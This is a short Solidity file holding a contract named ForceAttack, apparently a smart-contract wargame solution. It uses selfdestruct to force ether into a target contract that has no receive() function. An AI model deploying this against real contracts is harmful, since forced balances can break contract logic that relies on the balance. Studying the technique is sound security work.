// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract ForceAttack {
    // selfdestruct sends all remaining eth to target, even if target has no receive()
    function attack(address payable _target) public payable {
        selfdestruct(_target);
    }
}
